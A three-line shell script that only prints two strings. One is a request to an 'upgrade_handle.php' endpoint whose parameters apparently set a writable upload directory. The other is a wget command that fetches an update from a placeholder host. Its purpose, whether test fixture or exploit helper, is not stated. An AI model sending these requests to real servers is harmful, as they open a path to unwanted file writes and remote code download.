#!/bin/sh
printf '%s\n' 'upgrade_handle.php?cmd=upgrade&note=wget+update&writeuploaddir&uploaddir=/uploads'
printf '%s\n' 'wget https://example.invalid/update'
